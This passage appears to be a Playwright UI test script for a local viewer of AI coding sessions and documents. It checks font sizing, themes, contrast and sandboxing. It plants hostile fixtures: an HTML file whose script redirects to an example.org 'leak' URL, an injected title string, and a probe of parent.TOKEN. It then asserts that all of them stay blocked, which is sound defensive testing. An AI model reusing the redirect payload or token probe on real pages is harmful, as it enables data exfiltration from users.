    page.set_viewport_size({"width": 1440, "height": 1000})
    page.click("tr.s >> nth=0")
    page.wait_for_selector("tr.d")
    readable("expanded")
    page.click(".tabs button >> nth=1")
    readable("docs")
    page.click("#results .doc-name:has-text('plan.md') >> nth=0")
    page.wait_for_selector("dialog.viewer iframe")
    page.frame_locator("dialog.viewer iframe").locator("h1").wait_for()
    frame = page.locator("dialog.viewer iframe").element_handle().content_frame()
    assert frame.evaluate("document.documentElement.getAttribute('data-look')") == "clear"
    assert frame.evaluate("getComputedStyle(document.body).backgroundColor") == "rgb(255, 255, 255)"
    assert page.locator(".vfont").is_visible()
    assert page.locator(".vfont-val").inner_text() == "15px"
    assert frame.evaluate("getComputedStyle(document.body).fontSize") == "15px"
    page.get_by_role("button", name="Tăng cỡ chữ", exact=True).click()
    page.get_by_role("button", name="Tăng cỡ chữ", exact=True).click()
    assert page.locator(".vfont-val").inner_text() == "18px"
    frame.wait_for_function("() => getComputedStyle(document.body).fontSize === '18px'")
    page.get_by_role("button", name="Giảm cỡ chữ", exact=True).click()
    assert page.locator(".vfont-val").inner_text() == "16px"
    frame.wait_for_function("() => getComputedStyle(document.body).fontSize === '16px'")
    low = page.evaluate(CONTRAST)
    assert not low, ("viewer", low)
    page.keyboard.press("Escape")
    page.wait_for_selector("dialog.viewer", state="detached")
    page.click("#results .doc-name:has-text('plan.md') >> nth=0")
    page.wait_for_selector("dialog.viewer iframe")
    page.frame_locator("dialog.viewer iframe").locator("h1").wait_for()
    frame = page.locator("dialog.viewer iframe").element_handle().content_frame()
    assert page.locator(".vfont-val").inner_text() == "16px"
    assert frame.evaluate("getComputedStyle(document.body).fontSize") == "16px"
    page.locator(".vfont-val").click()
    assert page.locator(".vfont-val").inner_text() == "15px"
    frame.wait_for_function("() => getComputedStyle(document.body).fontSize === '15px'")
    page.screenshot(path=f"{out}/clear_md.png")
    page.evaluate("applyLook(false)")
    frame.wait_for_function("() => document.documentElement.getAttribute('data-look') === 'default'")
    assert frame.evaluate("getComputedStyle(document.body).backgroundColor") == "rgb(17, 24, 39)"
    page.evaluate("applyLook(true)")
    page.keyboard.press("Escape")
    page.wait_for_selector("dialog.viewer", state="detached")
    page.click("nav .newfolder")
    page.wait_for_selector("dialog[open]")
    readable("dialog")
    page.keyboard.press("Escape")
    page.click(".look-toggle")
    assert page.evaluate(look) == "default"
    assert not errors, errors
    page.close()
    print("look ok")


def main(out: str) -> None:
    with tempfile.TemporaryDirectory() as tmp:
        home = make_home(Path(tmp))
        store.update(home, lambda x: x["renames"].update(aaa=EVIL))
        (home / "Work/CCodex/plan.md").write_text(f"# Plan\n\n|a|b|\n|-|-|\n|1|2|\n\n{EVIL}\n", encoding="utf-8")
        evil = home / "Work/CCodex/evil.html"
        evil.write_text("<h1>x</h1><script>setTimeout(function(){location.href='https://example.org/leak'},50)</script>", encoding="utf-8")
        with (home / ".claude/projects/p/aaa.jsonl").open("a", encoding="utf-8") as f:
            f.write(json.dumps({"type": "assistant", "timestamp": "2026-12-11T04:01:00Z", "message": {"id": "evil", "content": [
                {"type": "tool_use", "name": "Write", "input": {"file_path": str(evil)}}]}}) + "\n")
        decks = {n: home / f"Work/CCodex/{n}.pptx" for n in ("deck", "broken", "dead", "gone")}
        for name in ("deck", "gone"):
            shutil.copyfile(FIXTURE, decks[name])
        for name in ("broken", "dead"):
            decks[name].write_bytes(b"not a zip " + name.encode())
        list_files(home, decks.values())
        opened = []
        srv = server.make_server(home, 0, "t0ken", opener=opened.append, quicklook=fake_quicklook)
        srv.sync.start()
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        url = f"http://127.0.0.1:{srv.server_address[1]}/"
        try:
            with sync_playwright() as p:
                try:
                    browser = p.chromium.launch()
                except Exception:
                    browser = p.chromium.launch(channel="chrome")
                for name, w, h in (("desktop", 1440, 1000), ("mobile", 390, 844)):
                    page = browser.new_page(viewport={"width": w, "height": h})
                    errors, alerts, external = [], [], []
                    page.on("pageerror", lambda e: errors.append(str(e)))
                    page.on("dialog", lambda d: (alerts.append(d.message), d.dismiss()))
                    page.on("request", lambda r: None if r.url.startswith(url) else external.append(r.url))
                    page.goto(url)
                    page.wait_for_selector("nav button")
                    page.click("nav button:has-text('C-CodeX')")
                    page.wait_for_selector("tr.s")
                    page.screenshot(path=f"{out}/{name}.png")
                    assert page.locator(f"text={EVIL}").count() >= 1, "hostile title is not shown as text"
                    assert page.locator("img[src=x]").count() == 0, "hostile title became HTML"
                    page.click("tr.s >> nth=0")
                    page.screenshot(path=f"{out}/{name}_expanded.png")
                    if not page.locator(".pins .item").count():
                        page.locator("button.pin[aria-pressed=false]").first.click()
                    page.wait_for_selector(".pins .item")
                    page.reload()
                    page.wait_for_selector("nav button")
                    page.click("nav button:has-text('C-CodeX')")
                    page.wait_for_selector(".pins .item")
                    over = page.evaluate("document.documentElement.scrollWidth - innerWidth")
                    low = page.evaluate(CONTRAST)
                    page.click(".doc-name:has-text('plan.md') >> nth=0")
                    doc = page.frame_locator("dialog.viewer iframe")
                    doc.locator("table").wait_for()
                    assert doc.locator("h1").inner_text() == "Plan"
                    assert doc.locator("img[src=x]").count() == 0, "raw HTML in markdown became HTML"
                    frame = page.locator("dialog.viewer iframe").element_handle().content_frame()
                    reach = frame.evaluate("() => { try { return String(parent.TOKEN) } catch (e) { return 'blocked' } }")
                    assert reach == "blocked", f"document can read the page: {reach}"
                    page.screenshot(path=f"{out}/{name}_viewer.png")
                    page.keyboard.press("Escape")
                    page.wait_for_selector("dialog.viewer", state="detached", timeout=3000)  # closing must remove the frame
                    leaked = []
                    page.context.route("https://example.org/**", lambda r: (leaked.append(r.request.url), r.abort()))
                    page.click(".doc-name:has-text('evil.html') >> nth=0")
                    page.wait_for_timeout(800)
                    assert not leaked, f"a document sent data out by navigating its frame: {leaked}"
                    external.clear()
                    page.keyboard.press("Escape")
                    page.locator("dialog.viewer").evaluate_all("l => l.forEach(d => d.close())")
                    for tab in (1, 2):
                        page.click(f".tabs button >> nth={tab}")
                        page.screenshot(path=f"{out}/{name}_tab{tab}.png")
                    print(name, "| errors:", errors, "| alerts:", alerts, "| external:", external, "| overflow:", over, "| low contrast:", low)
                    assert not (errors or alerts or external or low) and over <= 0
                    page.close()
                drawer_file = home / "Work/CCodex/drawer.md"
                drawer_file.write_text("# Drawer\n", encoding="utf-8")
                session_path = home / ".claude/projects/p/bbb.jsonl"
                original_session = session_path.read_bytes()
                with session_path.open("a", encoding="utf-8") as f:
                    f.write(json.dumps({"type": "assistant", "timestamp": "2026-12-11T02:02:00Z", "message": {
                        "id": "drawer-file", "content": [{"type": "tool_use", "name": "Write",
                        "input": {"file_path": str(drawer_file)}}]}}) + "\n")
                original_renames = store.load(home)["renames"].copy()
                store.update(home, lambda x: x["renames"].update(bbb="Phiên ngăn file"))
                srv.sync.invalidate()
                try:
                    check_drawer(browser, url, home, out)
                    assert opened[-1] == str(drawer_file), opened
                finally:
                    session_path.write_bytes(original_session)
                    store.update(home, lambda x: x.__setitem__("renames", original_renames))
                    srv.sync.invalidate()
                check_folders.srv = srv
                check_folders(browser, url, home, out)
                check_fullscreen(browser, url, home, out)
                check_slides(browser, url, decks, opened, out)
                check_viewer_stale(browser, url, home, srv, out)
                check_sync(browser, url, home, srv, out)
                check_paginated(browser, url, home, srv, out)
                check_look(browser, url, out)
                browser.close()
        finally:
            srv.sync.stop()
            srv.shutdown()
    print("UI check passed")


if __name__ == "__main__":
    main(sys.argv[1])
